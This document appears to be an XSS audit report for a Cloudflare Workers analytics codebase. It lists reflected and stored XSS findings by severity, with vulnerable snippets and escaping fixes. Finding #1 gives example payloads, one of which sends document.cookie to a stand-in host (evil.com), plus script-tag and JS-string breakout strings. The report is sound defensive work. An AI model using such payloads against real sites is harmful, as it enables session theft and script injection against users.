# XSS Vulnerability Audit Report

**Scope:** All `.mjs` files generating HTML responses (server-side template literals)  
**Codebase:** `visibility-analytics` (Cloudflare Workers + Hono)  
**Date:** 2025-01-28  
**Methodology:** Manual static analysis — every HTML-generating file was read in full, every dynamic variable traced to its data source, and every escaping call verified against its context (HTML / JS / CSS / URL).

---

## Executive Summary

| Severity | Count | Exploitability |
|----------|-------|----------------|
| **CRITICAL** | 1 | User-controlled input → JS string in `<script>` — direct reflected XSS |
| **HIGH** | 2 | `JSON.stringify` in `<script>` without `</script>` protection; raw error message in HTML |
| **MEDIUM** | 4 | Incomplete escaping, CSS/JS injection via brand config, token in JS string |
| **LOW** | 4 | Admin-only surfaces, env-var data, missing single-quote in local escape functions |
| **SAFE** | 10 | Properly escaped throughout |

The centralized `escapeHtml()` in `src/utils/sanitize.mjs` is well-implemented (covers `& < > " '`). Most files use it correctly. The critical issues are concentrated in **OAuth callback pages** and **inline `<script>` injection patterns** where `JSON.stringify` or raw string interpolation is used without `</script>` protection or `escapeJsString()`.

---

## Sanitization Infrastructure

### Centralized: `src/utils/sanitize.mjs`

| Export | Covers | Notes |
|--------|--------|-------|
| `escapeHtml(s)` / `esc` | `& < > " '` → `&amp; &lt; &gt; &quot; &#x27;` | ✅ Correct for HTML text & attribute contexts |
| `escapeJsString(s)` | `\ ' " \n \r </` | ✅ Correct for inline JS string contexts |
| `escapeAttr(s)` | Alias of `escapeHtml` | ✅ |
| `sanitizeColor(c)` | Validates hex/named CSS colors | ✅ Prevents CSS injection |
| `sanitizeUrl(u)` | Allows `http/https/mailto/relative` only | ✅ Prevents `javascript:` URLs |

### Re-export: `src/visualization/cockpit/utils/escaping.mjs`

Re-exports `esc` from `sanitize.mjs` + adds `rwStr()` (extract plain string from AI rewrite objects) and `truncate()`.

### Local Inline Functions (6 files)

Several files define their own `esc()` / `_esc()` / `escHTML()` covering `& < > "` but **missing single-quote (`'`)**. This is a minor vector only in unquoted HTML attribute contexts (not used in this codebase, so practical risk is negligible).

| File | Function | Missing `'` |
|------|----------|-------------|
| `src/workers/error-dashboard.mjs` (L60) | `esc()` | Yes |
| `src/workers/loading-page.mjs` (L23) | `escapeHtml()` | Yes |
| `src/workers/affiliate-pages.mjs` (L34) | `esc()` | Yes |
| `src/workers/affiliate-handler.mjs` (L496) | `_esc()` | Yes |
| `src/workers/ai-engine-test.mjs` (L749) | `esc()` | Yes |
| `src/sharing/share-email.mjs` (L133) | `escHTML()` | Yes |

**Recommendation:** Replace all local functions with `import { esc } from '../utils/sanitize.mjs'` to get single-quote coverage and maintain a single source of truth.

---

## CRITICAL Findings

### 1. Reflected XSS via `returnUrl` in OAuth Callback — `oauth-callback-router.mjs`

**File:** `src/oauth/oauth-callback-router.mjs` lines 302–303  
**Severity:** CRITICAL  
**Vector:** Reflected XSS (user-controlled query parameter → stored in KV → injected into `<script>`)

```javascript
<script>
  function closeOrRedirect() {
    if (window.opener) {
      window.opener.postMessage({
        type: 'oauth-success',
        provider: '${provider}',            // ← 'gsc' (constrained, safe)
        returnUrl: '${storedState.returnUrl || '/'}'  // ← USER-CONTROLLED
      }, '*');
      window.close();
    } else {
      window.location.href = '${storedState.returnUrl || '/'}';  // ← USER-CONTROLLED
    }
  }
  setTimeout(closeOrRedirect, 2000);
</script>
```

**Data flow:**
1. User initiates OAuth with `?returnUrl=PAYLOAD` query parameter
2. `returnUrl` is stored in KV state during `handleOAuthInitiate()`
3. After Google callback, the stored `returnUrl` is injected into inline JS without escaping

**Exploit:** `returnUrl` = `';document.location='https://evil.com/steal?c='+document.cookie;//`  
Or: `returnUrl` = `</script><script>alert(1)</script>`

**Fix:**
```javascript
import { escapeJsString } from '../utils/sanitize.mjs';
// ...
returnUrl: '${escapeJsString(storedState.returnUrl || '/')}'
```
Also add `returnUrl` validation (must start with `/` and not contain `://`).

---

## HIGH Findings

### 2. Script Injection via `JSON.stringify` in `<script>` — `oauth-integration.mjs`

**File:** `src/oauth/oauth-integration.mjs` lines 383–386  
**Severity:** HIGH  
**Vector:** Stored XSS if OAuth response data contains `</script>`

```javascript
<script>
  function proceed() {
    if (window.opener) {
      window.opener.postMessage({type: 'oauth-success', data: ${JSON.stringify(data)}}, window.location.origin);
      window.close();
    } else {
      window.location.href = ${JSON.stringify(returnUrl)};
    }
  }
</script>
```

**Issue:** `JSON.stringify()` does **not** escape the `</` sequence. If `data.userId` (which is a Google email/name) or `returnUrl` contains `</script>`, the script tag terminates early and arbitrary HTML/JS follows.

**Practical risk:** MEDIUM (Google emails won't contain `</script>`, but the pattern is fundamentally unsafe and could be exploited if data sources change).

**Fix:**
```javascript
const safeData = JSON.stringify(data).replace(/<\//g, '<\\/');
const safeReturn = JSON.stringify(returnUrl).replace(/<\//g, '<\\/');
// ...
data: ${safeData}
// ...
window.location.href = ${safeReturn};
```

Note: `buildClientDataJSON()` in `data-helpers.mjs` already implements this pattern correctly: `return JSON.stringify(payload).replace(/<\//g, '<\\/');`

---

### 3. Unescaped Error Message in HTML — `ai-engine-test.mjs`

**File:** `src/workers/ai-engine-test.mjs` line 315  
**Severity:** HIGH  
**Vector:** Reflected XSS if error message contains user-derived data

```javascript
function renderErrorPage(message) {
  return `...
<div class="error"><p>${message}</p>    ← NO ESCAPING
<p><a href="/dashboard">← Back to Dashboard</a></p></div>...`;
}
```

**Data flow:** `message` originates from error handling in the main request handler. If errors reflect query parameters, request headers, or malformed input, the message could contain HTML.

**Mitigating factor:** Endpoint is admin-only (behind admin auth check).

**Fix:**
```javascript
function renderErrorPage(message) {
  return `...<p>${esc(message)}</p>...`;
}
```

---

## MEDIUM Findings

### 4. Incomplete Manual Escaping of `authUrl` — `oauth-handler.mjs`

**File:** `src/workers/oauth-handler.mjs` line 206  
**Severity:** MEDIUM

```javascript
const safeUrl = result.authUrl.replace(/"/g, '&quot;').replace(/</g, '&lt;');
const html = `...<meta http-equiv="refresh" content="0;url=${safeUrl}">
  ...<a href="${safeUrl}">Click here</a>...`;
```

**Issue:** Only `"` and `<` are escaped. Missing `>`, `&`, `'`. The URL is used in both a `content="..."` attribute and an `href="..."` attribute.

**Mitigating factor:** `authUrl` is constructed server-side from Google OAuth URL components, so it's not directly user-controlled. But the escaping is fragile and incorrect in principle.

**Fix:**
```javascript
import { escapeHtml } from '../utils/sanitize.mjs';
const safeUrl = escapeHtml(result.authUrl);
```

---

### 5. `connectedPlatforms` Array Not Escaped — `cockpit-html-refactored.mjs`

**File:** `src/visualization/cockpit/cockpit-html-refactored.mjs` lines 153, 305  
**Severity:** MEDIUM

```javascript
<strong>Data from:</strong> ${(d.siteStats?.connectedPlatforms || ['GSC', 'Cloudflare', 'AI Engine']).join(' · ')}
```

**Issue:** Array elements from `d.siteStats.connectedPlatforms` are joined and injected without escaping. Values come from KV analytics data.

**Mitigating factor:** Values are typically static strings (`'GSC'`, `'Cloudflare'`, `'AI Engine'`), but they originate from stored analytics data that could theoretically be poisoned.

**Fix:**
```javascript
${(d.siteStats?.connectedPlatforms || ['GSC', 'Cloudflare', 'AI Engine']).map(p => esc(p)).join(' · ')}
```

---

### 6. CSS/JS Injection via Brand Colors — `share-cockpit.mjs`

**File:** `src/sharing/share-cockpit.mjs` lines 487, 555, 564, 696, 698  
**Severity:** MEDIUM  
**Vector:** CSS injection + potential JS breakout via `onmouseover` handler

```javascript
const primaryColor = brand.primaryColor || PLATFORM_DEFAULTS.primaryColor;
const hoverColor = brand.accentHoverColor || PLATFORM_DEFAULTS.accentHoverColor;
// ...
<a ... style="background: ${primaryColor}; ..."
   onmouseover="this.style.background='${hoverColor}'"
   onmouseout="this.style.background='${primaryColor}'"
```

**Issue:** `primaryColor` and `hoverColor` come from `brand` config (which includes user share data via `share.brand`). Pro/Agency tier users can set custom brand colors. Neither value is validated with `sanitizeColor()`.

In the `onmouseover`/`onmouseout` handlers, a malicious color value like `';alert(1);//` would break out of the JS string and execute arbitrary code.

**Also affects `renderShareError()`** (lines 680–698): same `primaryColor`/`hoverColor` in CSS without validation.

**Fix:**
```javascript
import { sanitizeColor } from '../utils/sanitize.mjs';
const primaryColor = sanitizeColor(brand.primaryColor) || PLATFORM_DEFAULTS.primaryColor;
const hoverColor = sanitizeColor(brand.accentHoverColor) || PLATFORM_DEFAULTS.accentHoverColor;
```

Note: `billing-page-template.mjs` already does this correctly — it uses `sanitizeColor(brand.primaryColor)` everywhere.

---

### 7. Share Token in Inline JS Without Escaping — `share-cockpit.mjs`

**File:** `src/sharing/share-cockpit.mjs` `buildShareCTA()` function (~line 565)  
**Severity:** MEDIUM

```javascript
onclick="fetch('/api/share-cta', {method:'POST',body:JSON.stringify({token:'${share.token}'}),..."
```

And in the engagement script (~line 575):
```javascript
fetch('/api/share-cta',{method:'POST',body:JSON.stringify({token:'${share.token}',event:'engaged',...
```

**Issue:** `share.token` is injected into inline JS `onclick` and `<script>` contexts without `escapeJsString()`. While tokens are typically UUID-like (safe characters), the pattern is vulnerable if token format changes.

**Fix:**
```javascript
import { escapeJsString } from '../utils/sanitize.mjs';
// In template:
token:'${escapeJsString(share.token)}'
```

---

## LOW Findings

### 8. Client-Side `innerHTML` Without Escaping — `admin-routes.mjs`

**File:** `src/workers/admin-routes.mjs` ~lines 440–456  
**Severity:** LOW  
**Vector:** Stored XSS via recommendation title/description rendered with `innerHTML`

```javascript
// Client-side JS:
container.innerHTML = recommendations.map(rec => `
  <div class="rec-card">
    <h3>${rec.title}</h3>          ← no escaping
    <p>${rec.description}</p>       ← no escaping
    <span>${rec.status}</span>      ← no escaping
  </div>
`).join('');
```

**Mitigating factors:** Admin-only endpoint (behind platform key auth). Recommendation data is AI-generated/admin-created.

**Fix:** Add a client-side `escHtml()` function (like `affiliate-pages.mjs` does) and wrap all dynamic values.

---

### 9. Unescaped `a.status` — `affiliate-handler.mjs`

**File:** `src/workers/affiliate-handler.mjs` ~line 294  
**Severity:** LOW

```javascript
<span class="badge badge-${a.status === 'active' ? 'green' : 'gray'}">${a.status}</span>
```

**Issue:** `a.status` from D1 database injected without `_esc()`. Used in both CSS class and text content.

**Mitigating factors:** Admin-only. Status values are constrained to `'active'`/`'pending'` by application logic.

**Fix:** `${_esc(a.status)}`

---

### 10. Unescaped `siteUrl` in `<title>` — `ai-engine-test.mjs`

**File:** `src/workers/ai-engine-test.mjs` line 340  
**Severity:** LOW

```javascript
<title>AI Engine Test Harness — ${siteUrl}</title>
```

While `esc(siteUrl)` is used in the body (line 427), it's unescaped in the `<title>` tag.

**Mitigating factor:** `siteUrl` comes from `env.SITE_URL` (environment variable, not user input). Admin-only endpoint.

**Fix:** `<title>AI Engine Test Harness — ${esc(siteUrl)}</title>`

---

### 11. Local Escape Functions Missing Single-Quote

**Files:** 6 files listed in the Infrastructure section above  
**Severity:** LOW

If any of these files use escaped values inside single-quoted HTML attributes, the `'` character would not be escaped. No such usage was found in the current codebase, but it's a latent risk.

**Fix:** Replace all local functions with `import { esc } from '../utils/sanitize.mjs'`.

---

## SAFE Files (Confirmed)

These files were fully reviewed and properly escape all user-controlled data:

| File | Escaping Method | Notes |
|------|----------------|-------|
| `src/workers/user-pages.mjs` | `escapeHtml` from sanitize.mjs | `domain`, `permissionLevel`, `productName` all escaped. `encodeURIComponent()` for URL params. |
| `src/workers/auth-gate-page.mjs` | `escapeHtml` from sanitize.mjs | `errorMessage`, `displayName`, `maskedEmail`, `brand.productName` all escaped. 916 lines, exemplary. |
| `src/workers/admin-users-dashboard.mjs` | `_escapeHtml` from sanitize.mjs | `email`, `source`, event names, detail text all escaped. Admin-only. |
| `src/workers/error-dashboard.mjs` | Local `esc()` | `severity`, `timestamp`, `context`, `message`, `requestId`, `userId` all escaped. Admin-only. |
| `src/workers/loading-page.mjs` | Local `escapeHtml()` | `userEmail`, `siteDomain` escaped. `workerUrl` is server origin. |
| `src/workers/user-settings.mjs` | `escapeHtml` from sanitize.mjs | `siteDomain`, `userEmail`, settings values all escaped. Timezone options are hardcoded arrays. |
| `src/workers/affiliate-pages.mjs` | Local `esc()` | `brand.productName`, tier names, steps, benefits all escaped. Client-side DOM-based escaping for API responses. |
| `src/sharing/share-management-page.mjs` | `escapeHtml` + `escapeJsString` from sanitize.mjs | `brand.productName`, expiry labels, scope/role metadata all escaped. |
| `src/sharing/share-email.mjs` | Local `escHTML()` | `senderName`, `taskTitle`, `shareUrl`, `senderEmail` all escaped. |
| `src/workers/billing-page-template.mjs` | `esc` + `sanitizeColor` + `escapeJsString` from sanitize.mjs | Exemplary usage of all sanitize utilities — tier names, taglines, pricing, gateway data, brand config all properly escaped. |

---

## By-Design Raw HTML Injection Points

### `cockpit-html-refactored.mjs` — `injections.afterHeader` / `injections.beforeBody`

**Lines:** 113, 189, 268, 331

```javascript
` + (injections.afterHeader || '') + `
// ...
` + (injections.beforeBody || '') + `
```

These accept **raw HTML** and inject it directly. This is **by design** — callers construct the injection content server-side:
- `share-cockpit.mjs` builds the share banner + CTA + deep-link script
- `cockpit-renderer.mjs` may inject additional UI elements

**Requirement:** The `injections` object must NEVER accept user-supplied HTML. All callers must construct safe HTML using escaped values. The current callers (verified) do this correctly, with the exception of the brand color issues noted in Finding #6.

---

### `buildClientDataJSON()` — `data-helpers.mjs`

```javascript
return JSON.stringify(payload).replace(/<\//g, '<\\/');
```

This function correctly prevents `</script>` breakout by replacing `</` with `<\/`. The resulting JSON is injected into:

```javascript
window.__cockpitData = ${jsonData};
```

**Status:** ✅ SAFE — properly handled.

---

## Recommended Fixes (Priority Order)

| # | Finding | Fix | Effort |
|---|---------|-----|--------|
| 1 | **CRITICAL:** `returnUrl` in oauth-callback-router | Use `escapeJsString()` + validate URL starts with `/` | 10 min |
| 2 | **HIGH:** `JSON.stringify` in oauth-integration | Add `.replace(/<\//g, '<\\/')` (match data-helpers pattern) | 5 min |
| 3 | **HIGH:** Unescaped `renderErrorPage` message | Wrap in `esc()` | 2 min |
| 4 | **MEDIUM:** Brand colors in share-cockpit | Use `sanitizeColor()` (match billing-page-template pattern) | 10 min |
| 5 | **MEDIUM:** share.token in inline JS | Use `escapeJsString()` | 5 min |
| 6 | **MEDIUM:** `connectedPlatforms` join | Map through `esc()` before join | 2 min |
| 7 | **MEDIUM:** Manual `authUrl` escaping | Replace with `escapeHtml()` | 2 min |
| 8 | **LOW:** Consolidate local escape functions | Replace 6 local `esc()`/`_esc()`/`escHTML()` with centralized import | 15 min |
| 9 | **LOW:** Client-side innerHTML in admin-routes | Add client-side `escHtml()` helper | 10 min |
| 10 | **LOW:** `a.status` and `siteUrl` | Wrap in `esc()`/`_esc()` | 2 min |

**Estimated total fix time:** ~60 minutes

---

## Appendix: Files Generating `text/html` Responses

All files returning `Content-Type: text/html` in the `src/` directory were identified and reviewed:

```
src/workers/user-pages.mjs              ✅ SAFE
src/workers/auth-gate-page.mjs          ✅ SAFE
src/workers/admin-users-dashboard.mjs   ✅ SAFE
src/workers/error-dashboard.mjs         ✅ SAFE (local esc, admin-only)
src/workers/loading-page.mjs            ✅ SAFE (local escapeHtml)
src/workers/user-settings.mjs           ✅ SAFE
src/workers/affiliate-pages.mjs         ✅ SAFE (local esc)
src/workers/billing-page-template.mjs   ✅ SAFE (exemplary)
src/workers/oauth-handler.mjs           ⚠️  MEDIUM — Finding #4
src/workers/ai-engine-test.mjs          🔴 HIGH — Finding #3, LOW — Finding #10
src/workers/admin-routes.mjs            ⚠️  LOW — Finding #8
src/workers/affiliate-handler.mjs       ⚠️  LOW — Finding #9
src/oauth/oauth-callback-router.mjs     🔴 CRITICAL — Finding #1
src/oauth/oauth-integration.mjs         🔴 HIGH — Finding #2
src/sharing/share-cockpit.mjs           ⚠️  MEDIUM — Findings #6, #7
src/sharing/share-management-page.mjs   ✅ SAFE
src/sharing/share-email.mjs             ✅ SAFE (local escHTML)
src/visualization/cockpit/cockpit-html-refactored.mjs  ⚠️  MEDIUM — Finding #5
src/visualization/cockpit/utils/data-helpers.mjs       ✅ SAFE (</script> protection)
```
